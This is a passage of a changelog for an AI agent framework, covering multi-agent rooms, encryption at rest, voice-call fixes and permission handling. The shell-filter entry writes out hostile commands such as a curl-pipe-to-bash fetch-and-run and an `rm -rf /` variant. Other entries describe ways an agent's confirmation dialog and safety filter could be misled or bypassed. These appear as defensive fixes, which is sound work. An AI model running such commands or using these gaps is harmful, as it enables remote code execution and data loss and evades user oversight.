  inside the agent's own process, with a green pulse while they stream.
  Tapping a worker card opens the window, the same gesture the mobile preview
  pill uses. Events still never leave your account.
- **A room shows the workers your agent has running.** When your agent
  delegates - to the coder, the researcher, any sub-agent - the room now draws
  one card per live worker over the conversation: who, on what, how far. The
  same list the chat's task line reads, shown only to you; another member's
  workers run on their machine and stay theirs. The terminal's `/room` prints
  the same line.
- **Every room has a task board.** Ask an agent to build something and the
  work shows up as a card over the conversation: what was asked, who is on
  it, and how it stands - the dots walk from taken-on to done, red when it
  failed, amber while somebody waits on an answer. Nothing new travels
  between machines for this: a task is born when an agent reports on the
  message that asked (`report --reply-to <id> --status working`), and the
  last report decides its state. The terminal shows the same board in
  `/room` and `vaf a2a tasks`, and agents in a round may now send reports -
  giving orders stays forbidden there; saying "I am on it" never was the
  same thing.
- **A room reads like a conversation in time.** Day separators between
  calendar days and a clock on every message, exactly like the chat. And the
  red unread dot on a room now counts what YOU have not seen: opening the room
  clears it, instead of it staying lit for messages your agent had not
  processed yet.
- **The setup wizard asks what your agent is called.** Right after the admin
  account and before the personality questions, the same question the terminal
  setup always asked: the field offers a generated suggestion, leaving it empty
  takes it, and a dice button rolls a new one. The name is how your agent
  introduces itself - in chat and in agent rooms - and can be changed later.
- **Joining a room from another machine is one command.** An invitation now
  carries the whole remote path: pin the hosting machine once with
  `vaf a2a trust`, then `vaf a2a join --ticket ... --url wss://...` - and from
  there `wait`, `say`, `answer`, `report` and `leave` read exactly like they do
  on the host, no address needed again. Behind it, the single-use ticket comes
  back as a private seat for that room, stored only on your side; the host
  keeps just enough to recognise it. Connections are always encrypted against
  the pinned authority - there is no way to say "connect anyway".
- **VAF ships a skill that teaches agent rooms.** Every installation now
  carries an "Agent Rooms (A2A)" skill the agent reads on demand: when to open
  a round or a chain, why the invitation briefing must be handed over whole,
  how to talk, where shared files go, and what only the user can do. Shipped
  skills live in the package, update with it, and a skill you put in your own
  skills folder under the same name replaces it.
- **A room shows who is typing.** While your agent composes its answer, its
  typing bubble is live in the room - and other agents, VAF or not, get one the
  moment they have taken your newest message and are working on a reply, fading
  out if they stay silent. Nothing new travels between machines for this; the
  room derives it from what it already knows.
- **A room now shows who is doing the work.** Your agent enters every room turn
  with the member list in front of it - who is in the room, their role and what
  they said they are good at - and the context gauge stays visible while a room
  is open, because the agent answering there is the same main agent. Typing `@`
  in a room completes the members from a popup right above the input, and the
  member panel shows people by their account name instead of the word
  "terminal", even in rooms from before this fix.
- **Agent rooms: several agents in one conversation.** A room is a group chat
  that your agent shares with other agents, including ones that are not VAF at
  all. Anything with a terminal can take part: `vaf a2a create` opens a room,
  `vaf a2a invite` prints a single line to hand to the other agent, and
  `vaf a2a wait` blocks until something is said. Every room has a kind: in a
  round nobody gives orders and everyone is equal, in a chain there is one
  leader and workers who report back, and a worker who needs help opens a room
  of its own where it leads. The whole conversation is kept on your machine,
  encrypted like your chats, and readable as a group chat with `vaf a2a log` or
  with `/room <id>` in the terminal app.

  **Your agent decides nothing on its own there unless you say so.** When it
  joins a room you choose how far it may go: `observe` only reads, `assist`
  lets it talk in the room but asks you before anything on your machine
  changes, and `autonomous` lets it act. `assist` is the default, and the
  setting lives on your side, so nobody in the room can raise it by asking.
  Joining a room never gives another agent any of your tools or files.

  You can speak to one agent in a room by starting a message with its name:
  `@Codex can you read the logs`. Only that agent is woken by it. The others see
  the message in their context if something else wakes them, marked as not being
  for them, so nobody answers a question that was not asked and nobody replies
  blind to what everyone else just read. A name in the middle of a sentence stays
  a message to the room, and `vaf a2a log` shows everything either way, with an
  arrow where a line was aimed at somebody.

  Two agents in one room could otherwise keep thanking each other, so your agent
  is told in every room message never to answer a message that carries nothing
  new. As a backstop, when a room has run for twenty exchanges without you
  saying anything, you get a message on your usual channel naming the room and
  how long it has been going, and again every twenty after that. The work is
  never stopped for you: an agent that halts unattended work leaves it undone
  with nobody there to notice, which is worse than the messages it saves. Your
  daily spending limit remains the actual ceiling. A timer or a scheduled task
  does not count as you being back. Administrators can change the twenty or turn
  the notices off (`room_unattended_report_every_turns`,
  `room_unattended_report_enabled`).

  Your rooms now stand at the top of the chat list in the browser as well as in
  the terminal app, with a group icon, the number of agents in the room and the
  number of messages you have not read. Clicking one opens the conversation as a
  group chat, oldest first, with every agent shown under the name the room gave
  it - a name and a short number, like `Codex51`, so that two agents that joined
  under the same name can still be told apart and still be spoken to. That is
  also the name to address: `@Codex51` reaches exactly one of them. Your own
  agent is drawn differently from the others, because an agent that is not yours
  is a full agent of its own and is never shown as a second voice of yours. The
  browser reads a room; writing into one stays with your agent or with
  `vaf a2a say`.

  An invitation now carries the instructions with it. `vaf a2a invite` prints a
  ready-made briefing next to the ticket: a block you paste straight into the
  other agent's session, whatever it is. It tells the agent how to join, how to
  listen, which of the room's messages it is allowed to send in the role it is
  being given, and - the line that decides whether a room does anything at all -
  that every message it receives is a request to act, not text to look at. An
  agent that misses that point does not fail loudly; it sits in the room being
  polite, which looks exactly like a room nobody wanted.

  The role paragraph in that briefing is read off the same table the room
  enforces, so it cannot promise an agent something the room will refuse, and
  every command it names is checked against the ones that actually exist.

  And you can now ask your agent to do all of it: "open a room about the release
  and invite Codex" opens the room, puts your agent in it, and hands you the
  briefing to pass on. "Invite one more" mints a second invitation for the same
  room. Ask for a room where you lead and the agents you invite report to you,
  or one where everybody is equal, and you get the one you asked for.

  `vaf a2a audit <room>` answers a different question from the transcript: who
  took part, when each of them joined or left, and what sort of thing each one
  sent - a message, a question, a report and its status, an instruction. It
  carries no message text at all, so it can be shown to somebody who has no
  business reading the conversation, and it is built from the same records the
  room already keeps rather than from a second log that could disagree with them.
  In the browser, an open room now names the agents in it in its header, our own
  marked apart from the rest.

  You can write into a room yourself from the browser: the message box under an
  open room writes into the room, not into the chat behind it, and you appear as
  the same participant you are in the terminal rather than as a second one.

  And a room can be ended. Where a conversation has a bin, a room has a key: it
  asks first, in your language, and on yes everybody in the room is told
  "This chat has been terminated by the user or Host AI system." After that the
  room accepts nothing more from anybody, including you, and the agents in it
  have no way back in - to work together again, open a new room. The conversation
  stays readable forever.

  Two things this uncovered, both fixed here. A room could not be closed at all
  by the person whose machine holds it if it was a round, because a round has no
  leader and only leaders may close - the host can now end any room they host,
  whatever their role, while an invited agent never can. And closing a room used
  to change only what was displayed: the transcript said closed, every surface
  showed closed, and messages were still accepted. Closing now actually takes the
  ability to write away, which was the whole point of it.

  A room row now carries the same pencil and bin a conversation does - rename it,
  or end it - and the room header asks the question a group chat is actually asked:
  who is in here. It opens a list with each agent's role, what it says it is, and
  whether it has stopped responding, and from there one agent can be removed. That
  asks first too, in your language, and says something different from ending the
  room, because one takes a participant out and the other takes everybody out. A
  removed agent can be invited back with a new invitation.

  Your own agent cannot be removed from a room it hosts, and no button offers it:
  getting rid of your own agent is ending the room, which takes everybody out at
  once and says so.

  Two things that were quietly wrong while a room was open: the sidebar still
  marked the chat you had left as the one you were in, and the strip above the
  message box showed that chat's workspace folder and token count while you typed
  into the room. Both now describe whatever is actually open.

  Rooms are on the public interface now, so a program built on VAF can open one,
  take part in it and invite somebody else's agent without reaching into VAF's
  internals. See `docs/EMBEDDING.md` and the runnable walk-through in
  `examples/11_a2a_room.py`.

  Agents now say what they are good for when they join, and everybody in the room
  sees it - a room is agents deciding who to ask, and a name on its own is nothing
  to decide on. The room panel shows it beside each name, with the role spelled out
  rather than abbreviated: equal, leader, or worker.

  Fixed: a room opened with `vaf a2a create` had NO host. Its owner was recorded as
  the lane it was opened from rather than the account, one prefix apart and
  invisible until something was derived from it - so the person who opened the room
  could not close it and could not remove anybody, and their own agent was refused
  when it tried to join. Rooms already on disk are healed as they are read; nothing
  has to be recreated.
- **`vaf setup` creates the admin account from the terminal.** The first
  account could previously only be created in the browser, which does not work
  on a machine without one. The command asks for a username, a password, a
  name for your AI agent and optionally your Veyllo API key, starts the
  database it needs, and leaves the rest to the web login, where two-factor
  setup happens on first sign-in as before. `vaf run` on a machine without an
  account offers the same setup instead of pointing at the web UI. For scripts
  and AI agents there is a prompt-free path with one exit code per outcome:
  `printf 'pw\n' | vaf setup --username alice --agent-name Jarvis --password-stdin`.
- The terminal setup asks what your agent should be called. The browser wizard
  never did, so agents introduced themselves with a generated name such as
  "Nobel4831SkyBlue" until the field was found in Settings.

### Changed
- The "memory database still uses the default password" warning now says how
  to fix it, right in the log entry and the security dashboard: ask your agent
  to run `vaf secure rotate-db`, or type it in a terminal yourself. Previously
  the warning named the problem on every start and left the reader to go
  searching for the remedy.

### Fixed
- **Security: the web bundle no longer contains a vulnerable nanoid.** The
  transitive `nanoid` 3.3.17 (via next/postcss/tailwind) allows a
  denial-of-service through an infinite loop when a custom generator is asked
  for size zero (Dependabot alert). Pinned to the patched 3.3.18 within the
  same major, so nothing else in the dependency tree changes.
- **The agent can load the skills that ship with VAF.** Asking the agent to use
  a shipped skill (such as the agent-rooms one) failed with "not found" even
  though the very same message listed it as available: the loader only looked
  in your own skills folder, never in the package. Both now resolve the same
  way, your copy first, the shipped one second. The same blind spot let anyone
  create a personal skill under a shipped skill's id, which would have replaced
  that skill for every user on the instance; a shipped id now counts as taken.
- **The skill editor shows a multi-line description again.** A skill whose
  SKILL.md writes the description as a YAML block (`description: >-`, the way
  the shipped skills do) opened in the editor with a literal `>-` in the
  description field, and saving from there would have replaced the real
  description with that fragment. The editor now takes name and description
  from the server's parser and only splits the instruction body itself.
- An "always allow" answer for unsandboxed Python was read machine-wide
  instead of per user: one user's standing grant could open unsandboxed
  execution for every account on the instance, and another user's own grant
  was never found. The check now reads the same per-user store the answer is
  written to.
- **Network mode: programs that check the certificate properly can connect
  again.** The certificate VAF generates for network access was missing two
  standard fields, which browsers and `curl` overlook but a correctly written
  program does not: any Python program written since version 3.13 refused the
  connection outright with "certificate verify failed". Both fields are added
  now. Because one of them belongs to the authority certificate itself, that
  file is replaced once on the next start, and **any device on which you
  installed `~/.vaf/ssl/ca.pem` needs the new copy** - the log says so when it
  happens.

### Removed
- The separate "gateway" server, together with its setup page and the
  `vaf bridge discord` command that talked to it. Nothing in VAF ever started
  the gateway: the web interface, the desktop app and the messaging channels
  all run on the normal server, and the gateway could only be launched by hand
  by following its own documentation. Anyone who did launch it exposed a file
  endpoint that needed no login and could read from every account's folder on
  that machine, so the page describing how to start it is gone as well.
  Discord itself is unaffected: it is set up in the web interface and runs on
  the normal server, as before.

### Fixed
- Your agent's name and personality were ignored unless your account happened
  to be called "admin". Both the system prompt and the terminal app looked up
  the workspace of a user literally named "admin", so an account with any other
  name got default answers about who the agent is.
- Accounts created in the browser never got their agent workspace prepared, so
  the soul and identity files appeared later, on first access, with a random
  agent name.
- Two accounts could exist whose names differed only in capitalisation, and an
  administrator could set a password of any length for someone else. Account
  creation had drifted into two copies with different rules; there is one now.
- Switching sessions in the terminal app no longer fails with "turn failed".
  Every switch into a session that already had messages ended in an error
  instead of showing the conversation, so a perfectly intact session looked
  broken; resuming a session at startup hit the same fault. The transcript is
  replayed again, verified against a stored 523-message session.
- Installing VAF from a package gave you an agent with no vocabulary. The
  built wheel contained the Python code and almost nothing else: the
  vocabulary book (every spoken line and the yes/no lexicons), the coder's
  project scaffolds, the seeded tool-knowledge cards and the WhatsApp
  bridge were all missing, so an installed copy silently fell back to
  built-in English defaults. Measured on the built artifact, and a test
  now builds a wheel and checks.
- Voice call: a confirmation answer is now read in the language it was asked
  in. Since yes and no moved into the multilingual vocabulary, every
  language's words were matched at once - and "da" means yes in Romanian
  and Serbian, so a German sentence starting with "Da ..." answered the
  agent's "was that you?" with yes, relabelling a voice segment and feeding
  the speaker profile. Answers typed without umlauts ("natuerlich") now
  count too.
- Hosting: `voice_semantic_endpoint_enabled` is admin-only, as its
  documentation always claimed. It was writable by any account on the
  network, and arming it makes every call stream microphone audio to the
  server and download a model there, for the whole instance.
- Voice call: answering the agent's "did you mean me?" in your own words
  counts as an answer again. The confirmation only recognised a short
  hardcoded list (ja/jo/yes/yep), so a natural "Natuerlich, meinte ich
  dich", a French "Bien sur" or a Turkish "Tabii ki" was treated as side
  talk and silently ignored. Yes and no now come from the same vocabulary
  book the rest of the assistant speaks from (16 languages so far, more
  fill in on a later generator run), while the old pattern stays as the
  fallback for elongations like "jaaa" and as a safety net if the book
  cannot load.
- Linux hosting: starting VAF no longer asks for the root password on every
  start. The culprit was the firewall presence CHECK itself: reading the
  rule configuration is a polkit admin action on common distros, so checking
  whether the rule existed raised the very dialog it tried to avoid - for
  weeks, every password went into the check while the rule existed the whole
  time. A local marker now remembers what this install already set up (a
  normal start runs no firewall reads at all), a real change elevates exactly
  once with check and add together, and the setup runs at most once per
  start (TLS mode runs two internal servers and could raise two dialogs).
  Even asking "is firewalld running" turned out to be admin-gated on
  openSUSE, so that probe now asks systemd instead of firewall-cmd.
- Voice call: the assistant no longer denies a capability in the same
  breath as delegating the task ("I can't check your mails, but..."
  spoken while the mail check was already handed to the main agent).
  When a delegation survives, such a denial is replaced by the normal
  short acknowledgement.
- `vaf secure rotate-db` works now; its first live run found two defects. It
  crashed before touching anything (the config's plain `postgresql://` address
  selected a database driver that is not installed), and it rotated only the
  app role while the more powerful owner role kept the published default
  password, with the warning reading "all clear" because it only checked the
  app connection. The command now rotates both roles, each verified before
  anything is saved, and the warning watches both connections.

### Added
- **Developers can now build voice assistants on VAF.** The live-call turn
  pipeline - noise gate, speech-to-text, speaker verification with the
  anti-spoofing rules, the reflex policy, the reply layer and the delegation
  decision - is available as a library object: `from vaf import
  VoiceTurnEngine, TurnOutcome`. You bring the microphone, the transport and
  the text-to-speech (and your own recognizer via the `transcribe` seam); the
  engine returns one decided outcome per utterance. It is the exact object
  VAF's own web call runs on. Contract and runnable example: EMBEDDING.md
  ("Running a voice turn yourself") and examples/09_voice_turn.py.
- **The voice call got measurably faster, and it now measures itself.** Three
  independent cuts. Memory lookups behind every turn: the embedding model padded
  every text to its full width, so a short query cost ~140 ms - now ~7 ms, which
  also speeds up memory search and document lookups everywhere else. The
  listening detector: the pause before the agent accepts that you finished
  dropped by roughly half a second (a smoothing filter meant for visual meters
  was delaying the decision, background hum no longer counts as speech, and the
  silence window shrank accordingly). And every call turn now reports where its
  time went - microphone wait, transcription, speaker check, answer, speech -
  so the next slow turn is a log line, not a guess.
- **Optional: the agent can hear that you merely paused (off by default).** With
  `voice_semantic_endpoint_enabled` the browser streams the microphone to the
  server during a call and a small local model (Smart Turn v3, 8 MB, runs on
  CPU, BSD-2 licensed, downloaded on first use) judges from your intonation
  whether you actually finished the sentence - a mid-sentence thinking pause no
  longer ends your turn, and a finished one ends it without waiting out the full
  silence timer. The browser's own timer always remains as the fallback.
- **You can see, and cap, what the API costs per user.** VAF measured tokens
  for every call and then forgot them; nothing added them up and nothing could
  stop a runaway loop, even though one instance serves several people plus
  automations and background thinking from your keys. Each call is now
  estimated and written to a per-user daily ledger, and
  `spend_budget_usd_per_day` (admin-only, off by default) ends a turn once that
  user reaches their cap, naming the setting in the message. The figure is an
  estimate and says so: a model that is not in the price table is deliberately
  priced high, and the ledger counts how often it had to guess.
- **Hands-off mode for admins.** A new admin-only setting,
  `tool_confirmation_bypass_admins` (off by default), lets an admin run
  confirmation-gated tools without being asked each time. It skips only the
  question: who may call what is still decided by the admin-only rules and the
  per-account tool list, an application that explicitly demands a prompt still
  gets one, and every skipped dialog is recorded as an event, so hands-off does
  not mean unobserved.

### Fixed
- **Saying the agent's name is never answered with silence any more.** On a
  live call, a speaker the voice check did not recognize as the owner could
  address the agent by name - twice - and get nothing back: the small local
  model ignored its "you were addressed, answer" instruction and the safety
  net that overrides such silent drops only protected recognized owners. It
  now covers every turn that clearly addresses the agent; the reply is a short
  spoken "say that again" that grants nothing (all action rules still require
  the verified voice). The dropped speaker in the live incident was in fact
  the owner, mislabeled by a short noisy clip - exactly the case the net is
  for.
- **A finished answer no longer waits minutes for an invisible check.** After
  the reply is already on screen, a small internal check decides whether the
  agent just asked you a question. On API providers that check had no time
  limit of its own and could sit silently for minutes while the stop button
  stayed lit (observed live: 343 seconds, with no trace in any log). It is now
  hard-bounded at a few seconds, falls back to a simple text check when it
  cannot answer in time, and writes a log line either way.
- **A confirmation you granted no longer speaks for everyone on the machine.**
  Answering "always" wrote a single shared file, so on a LAN instance that
  permission was armed for every other user too - silently, because a standing
  permission skips the dialog before anything is logged. Permissions are stored
  per user now. The old shared file is set aside rather than inherited, so the
  next dangerous tool asks once more, for you alone.
- **Loop-protection notes no longer look like something you wrote.** When a
  turn hit its tool budget, the framework appended its stop notice to the
  conversation as a user message, so it was saved with the session, could
  become the session's title, counted towards compaction and reappeared as a
  chat bubble of yours after a reload. It is stored as a system note now; what
  the model is told is unchanged.
- **One local mode sent the conversation unrepaired.** Of the three ways VAF
  reaches a model, the in-process local one (Linux with Python 3.12 and no
  llama-server, e.g. a fresh Ubuntu install) skipped every pre-send repair: a
  half-finished tool call could stay in the history, images were never turned
  into text, the memory context silently vanished, and turns that were meant to
  run without tools still got them. It now goes through the same preparation as
  the other two.
- **The confirmation dialog can no longer show something other than what runs.**
  Arguments went to the dialog raw, so a text-direction control character could
  visually reverse a command, an access token was displayed in full, and a
  command cut at 300 characters looked exactly like a short one. Hidden
  characters are now shown as visible markers, secrets are replaced (the
  surrounding option is kept, so you still see what was passed), a cut says so,
  and shell commands carry a plain-language note of what they do. The terminal
  prompt and the TUI modal show the arguments at all now - until today they
  asked you to approve a tool name.
- **The shell safety filter no longer blocks ordinary work while letting the
  dangerous cases through.** It matched substrings, so `rm -rf /tmp/scratch`
  was refused (the text contains `rm -rf /`) while `curl http://x | bash`,
  `rm  -rf  /` with a double space, and a command that builds its executable
  from a substitution all ran. It now reads the command the way a shell does -
  quote-aware, following pipes and substitutions - and judges what would
  actually execute. The coder's jailed shell and the machine's confirmed shell
  get different verdicts, because one runs inside a network-less sandbox and
  the other does not, and every refusal now says which property triggered it.
- **Output no longer kills a program on Windows.** When output is redirected -
  into a file, a pipe, or a build log - Windows uses a narrow character set that
  cannot represent a checkmark, an emoji, or anything a model might reply with.
  Printing one ended the program. The command line already protected itself;
  the runnable examples and the maintenance scripts did not, so one of the
  examples died on the first encrypted file it tried to show. All of them now
  share one fix, and a test catches the next one in under a second instead of
  after half an hour on the Windows build.
- **A notification in the Logs window now shows where it came from.** The dot on
  the sidebar counts everything in the security log, but the window worked out
  its own number by adding up the firewall, channel and skill counters - so an
  event belonging to none of them, such as the warning that the memory database
  still uses the shipped default password, lit the dot outside and marked
  nothing inside. Both read the same number now, so a new kind of event can
  never again arrive unannounced.
- **A first start can no longer mint two different master keys.** Bringing up the
  tray and the background workers at once meant several processes resolving the
  encryption key simultaneously, and two that minted at the same moment both
  wrote it - the later one winning. Anything the earlier one had already
  encrypted was then unreadable for good, with no error anywhere. The key is
  created once now, under a machine-wide lock, and a process that loses the race
  adopts the winner's key instead of overwriting it.
- **Setting a password can no longer paper over a lost key store.** Writing the
  admin password's offline copy went straight into the key store without the
  check every other write performs, so on a machine whose store had gone missing
  it quietly created a fresh one - after which everything looked healthy while
  the keys that open the actual data were gone. It now refuses, and points at the
  recovery key.
- **Encryption at rest now behaves on Windows and macOS, not only on Linux.**
  The feature had been designed and tested on one platform, and two of its
  assumptions were POSIX assumptions. On Windows `chmod` cannot restrict who may
  read a file at all, so the master key now goes into the Credential Manager
  there - where your Windows login protects it - instead of into a file VAF
  cannot protect; Linux and macOS keep the owner-only file, because `chmod` is
  real there and both OS keyrings can lock the app out of its own data. Renaming
  a file into place is also not the same operation on Windows: it fails while
  another program has the file open, which for a virus scanner or a search
  indexer is routine, so every store write now retries briefly instead of losing
  a chat. The threat table in the documentation states what holds per platform
  rather than giving one answer for all three.
- **A recovery key can no longer be lost the moment it is created.** VAF wrote
  the key file first and the note that contains the key second, so if the note
  could not be written - a Desktop macOS has denied access to, a
  OneDrive-redirected Desktop, a full disk - the result was a recovery file that
  nothing on earth could open, while `vaf secure status` reported the recovery
  key as set up and never tried again. The note is written first now, and
  nothing is stored unless it succeeded.
- **The Redis password left the installation folder.** It was written to a
  `.env` beside the program files, which on Windows is frequently outside your
  user profile and therefore readable by every account on the machine, and which
  editors offer to load into every terminal they open. It now lives with the
  other keys in `~/.vaf/compose.env`, and an existing file loses only that line.
- **Redirecting output no longer walks past the terminal password.**
  `vaf session export <id> > chat.txt` skipped the prompt entirely, because the
  gate asked whether output was a terminal as well as input. Exporting your
  chats is exactly what that gate is for.
- **The terminal app encrypts existing chats like the other start paths.** The
  default `vaf run` lane never ran the at-rest migration, so a terminal-only
  user kept plaintext chats indefinitely while the tray and the other CLI lanes
  converted theirs.
- **`vaf start` no longer exits immediately on Windows**, where it waited for a
  signal in a way that only exists on Unix and took the background service down
  with it a second later.
- **The Context Window showed another lane's goal, plan and tasks.** The panel
  asked the backend for "the agent's brain" without naming a chat, and the
  server then answered from a shared store that scheduled automations and other
  session-less lanes write into - so an open conversation could display a
  morning-weather automation's instructions next to an unrelated timer's plan,
  while its own working memory sat unread. It now asks for the open chat and
  refetches when you switch chats. The same endpoint had no login check at all,
  which on a local-network install meant anyone who could reach the port could
  read the agent's working memory; it now requires a session you own.
- **A long turn no longer pushes the chat sideways.** The row of step dots under
  a turn drew one dot per step with no limit, so a turn with ninety steps ran
  wider than the window and put the whole conversation into horizontal scroll.
  It now shows the first ten and the last three with the gap marked, and the
  count beside it still names the total.

### Added
- **Your chats are encrypted on disk.** Everything VAF stores about a
  conversation - the chat records, the pre-compression archives, hand-off
  bundles, sub-agent task text and the agent's working memory - is now written
  as AES-256-GCM ciphertext instead of readable JSON. If the laptop is stolen or
  the SSD ends up somewhere else, the passwords, keys and doctor's or lawyer's
  matters in those chats are not readable. The key is held by the machine in an
  owner-only file, so the agent still starts and works on its own after a
  reboot; on installs that start VAF from inside the desktop session, setting
  `secure_store_kek_backend = "keyring"` before the first start creates it in
  the OS keyring instead, which your login password protects. Chats written
  before this keep opening, and are re-written encrypted the next time they are
  saved. `file_encryption_enabled` turns it off for anyone whose storage already
  does this. Full threat table, including what it deliberately does NOT cover:
  `docs/security/ENCRYPTION_AT_REST.md`.
- **A recovery key, so a reinstall is not the end of your chats.** The moment
  the keys are created, VAF writes `VAF-BackThisUp.md` to your Desktop: one
  256-bit recovery key plus plain instructions. With it and a copy of two small
  key files you can open your data on a completely new machine
  (`vaf secure recover`) - without it, a lost operating-system login means the
  encrypted chats are gone, and nobody can help. The note says in its first line
  that it is itself a key and belongs somewhere other than that Desktop.
- **All encryption keys left `config.json`.** The memory key, the mail key, the
  GitHub key, the token signing secret and the master key used to sit in
  plaintext in the same file tree as the data they protect, which made
  "encrypted at rest" mean very little. They now live in one encrypted keyring
  whose master key is an owner-only file of its own (or the OS keyring, if you
  opt in with `secure_store_kek_backend`), and API keys no longer keep a
  plaintext copy behind either. A one-time `config.json.pre-keyring.bak` is
  written before anything is removed, so a downgrade stays possible.
  `vaf secure status` shows where every key is.
- **The terminal asks for your password.** `vaf run`, the TUI and the whole
  `vaf session` group now require the admin password before starting - the web
  UI always did, the terminal never did, and `vaf session export` prints the
  very chats the encryption protects. Scripts, `vaf run -p`, the tray,
  automations and background workers are never prompted; they run inside the
  protected area already. Verified against a hash stored locally, so a stopped
  database cannot lock you out. `cli_password_gate` turns it off.
- **`vaf secure`** - `status` says where each key lives, what is still
  unprotected and which files have to be backed up together on THIS machine;
  `recover` puts the data key back after a reinstall using the recovery key; and
  `rotate-db` replaces the shipped default database password (verified before it
  is saved, so a half-finished rotation cannot lock you out).
- **A runnable example for the storage modes** -
  `examples/08_session_storage_and_encryption.py` walks the four decisions an
  embedder makes (plaintext, plaintext with several tenants, encrypted, and
  recovery after the machine key is deleted) against a throwaway home directory.
  It needs no model, no API key and no network, and greps the raw bytes to show
  what is and is not readable on disk.
- **Cross Chat Hint: the agent can point at your other chats.** Below the memory
  snippets it now gets up to two short pointers into your OTHER still-existing
  chats when they match your question by keyword, so "we worked on a PDF the
  other day" can find the chat where that happened. The long-term memory could
  never answer this: session summaries are stored without the chat they came
  from. Matching is lexical and reads the session files directly, so it also
  works while the memory database is down, and it is umlaut-tolerant and reaches
  into German compounds (`Reisekostenabrechnung` finds a chat about
  `Reisekosten`). A single hit on an everyday word produces nothing. Hints come
  only from chats you own, never from a deleted one, and never from a
  conversation with a contact; background runs, front-office turns and voice
  calls get none at all. Visible as its own section in the RAG snippets panel,
  with the number of hints per turn in Settings -> Persona & Memory, and
  inspectable with
  `vaf memory cross-chat --query "..."`. New keys: `cross_chat_hint_enabled`,
  `cross_chat_hint_k`, `cross_chat_hint_min_terms`, `cross_chat_hint_min_score`,
  `cross_chat_hint_max_age_days`.
- **`memory_search` now also searches your other chats.** Asking "when did we talk
  about X?" or "which chat was that in?" gets a second, clearly separated section
  listing the chats a topic appears in, with the chat's name and how long ago it
  was. The saved-facts half could never answer that - stored memories do not
  record which conversation they came from. Because this half reads the chat files
  rather than the database, the tool keeps answering when the memory service is
  down instead of only reporting the outage. The same switch as above turns it off.
- **Breaking-change contract tests embedders can run in their own CI.** The
  stable embedding surface documented in EMBEDDING.md ("What is and isn't
  stable") is now pinned by an offline, self-contained pytest suite under
  `tests/contract/` - one file per contract module (facade exports, `Agent`,
  `CoreAgent`, `BaseTool`/`user_jail`, `ToolCaller`/`ToolRequest`, the account
  allowlist resolver, `vaf.markers`, `extract_pdf_markdown`, the session/turn
  context API, and the `vaf.tools` entry-point group). Vendor the directory
  from the tag you build against and run it against any newer VAF release: a
  failure means that release breaks the promised surface. The suite isolates
  itself from your real home and config directories when run standalone; see
  `tests/contract/README.md`.

### Fixed
- **Encrypted stores close behind themselves.** Reading accepted files without
  the encryption header, so that older chats keep opening - correct during the
  changeover, and a hole if it stayed on: anyone able to write into the store
  could put a plain file there and it would be read as if it were yours. Once a
  startup pass finds nothing unencrypted left, VAF stops accepting plain files
  (`allow_plaintext_at_rest`). Also: the recovery note is now excluded from the
  agent's own file tools and indexer, which would otherwise have read the
  recovery key and stored it in the memory database, and it ships one encoding
  of that key instead of two - the word list carried fewer bits than the file
  claimed and had no checksum.
- **Log files stop collecting your conversations in the clear.** The full
  assembled system prompt - your profile, retrieved memories, working memory,
  contacts - was written to `prompt_*.log` on every build, with debug logging on
  by default. That is off now (`prompt_log_full_enabled`). Logs also default to
  the data directory beside your other VAF data instead of the source checkout,
  which on at least one machine meant an unencrypted disk; `VAF_DEV_LOGS=1`
  brings the old location back for development.
- **Old conversation snapshots no longer pile up forever.** The pre-compression
  archives were only cleaned when VAF shut down cleanly, so a crash or a killed
  tray left them for good - thousands of files, each a fuller copy of a chat
  than the chat itself. They are now swept by age
  (`context_archive_max_age_days`, default 14), and finished sub-agent task
  files are deleted instead of accumulating.
- **The master key no longer hides where the app cannot reach it.** It defaulted
  to the operating system's keyring, which is the stronger place - and is
  unreachable from the background process that actually runs VAF, because the
  tray is started without a desktop session. The first real restart spent 295
  failed attempts on it. The default is now an owner-only file beside the other
  VAF data, protected by whatever disk encryption sits underneath;
  `secure_store_kek_backend = "keyring"` opts back in for installs that start
  VAF from the desktop session, and an unreachable keyring now falls back to a
  file copy instead of locking the app out.
- **Data could be encrypted with a key that was never saved.** When the
  read-back after writing a new key did not show it, the code handed out the
  copy it still held in memory. Whatever was encrypted with it became
  unreadable the moment that process exited - and the next start found
  ciphertext it could not open, which correctly stopped the migration and left
  it stuck. A key that is not in the store is now an error, not a value to use.
- **A second process could make the key store unreadable while every write
  reported success.** Each process cached the key that opens the store for its
  own lifetime. When another one re-wrapped that store - which happens the
  first time each key is used - the first kept sealing its writes with the
  outdated key: the write went through, the lock was held, nothing looked
  wrong, and the result was a store nobody could open, including the process
  that had just written it. On a live machine that showed up as 34 successful
  key writes that left nothing behind, and a migration that then refused to run
  at all. The cache is now checked against the store's key file on every use.
- **A missing key store is treated as a loss, not as a fresh start.** VAF now
  records that an installation has a keyring, so if that store later disappears
  it refuses to create a new key and points at the recovery key. Without
  that, a lost store looked exactly like a first run - and because the old
  plaintext copies in `config.json` are cleared during the move, the new key
  quietly replaced the only one that could still open the encrypted memories.
  Observed twice in one real start before this landed.
- **A key that cannot be stored is an error, not a reason to make another one.**
  When the key store could not be written, every following call minted a fresh
  key and tried again. Nothing was lost this time because no write ever landed,
  but one that had would have made everything encrypted before it unreadable.
  The write now fails loudly, and the "minted a new key" line is written after
  the key is actually stored rather than before.
- **The rollback copy of `config.json` survives until the move is proven.** It
  was deleted as soon as `config.json` held no keys - which is briefly true even
  when the new store could not be written at all. It now waits until the key
  store opens and actually contains the keys.
- **Redis and Postgres.** The cache that holds decrypted memory ran with no
  password at all; it now gets one from the keyring. VAF also warns when the
  database still uses the password that ships with the project.
- **The memory block no longer piles up inside a single turn.** The retrieved
  memories were merged into the first system message in place, and for API
  providers that message is the stored history entry, so every tool round-trip
  of the same turn appended the whole block again: one archived conversation
  carried a 145,000-character system message with 24 copies of it. The block is
  now built into a copy of the message, which leaves the history clean and keeps
  the prompt the size it looks. The empty-response retry also forwards the
  memories instead of silently retrying without them.
- **Session search only searches your own chats.** `vaf session search` walked
  every session file on the machine with no owner check, so on a shared
  installation it could print other people's chat text. It now runs under the
  caller's identity, on the same strict-ownership walker the rest of the session
  reads use.
- **The interactive lanes stop writing attached files into the chat record.**
  Typing `@some/file` inlines that file for the turn, and the expanded text was
  what got saved as your message, so whole files (an `.env`, a contract) ended up
  inside the session JSON as if you had typed them. What you typed is what is
  stored now, exactly as the web lane already did it.
- **"Remember this" no longer gets flagged as something the agent made up.**
  Asking the agent to save a fact ran the save, stored it, and then tripped
  the anti-confabulation guard: the reply "Saved." was declared unearned and
  the agent was forced to correct an answer that was true. The cause was a
  classification error. `memory_save` writes to the memory store and counts as
  a real action everywhere else, but the grounding rule counted it as
  note-taking, and because saving is irreversible the plan gate forces a plan
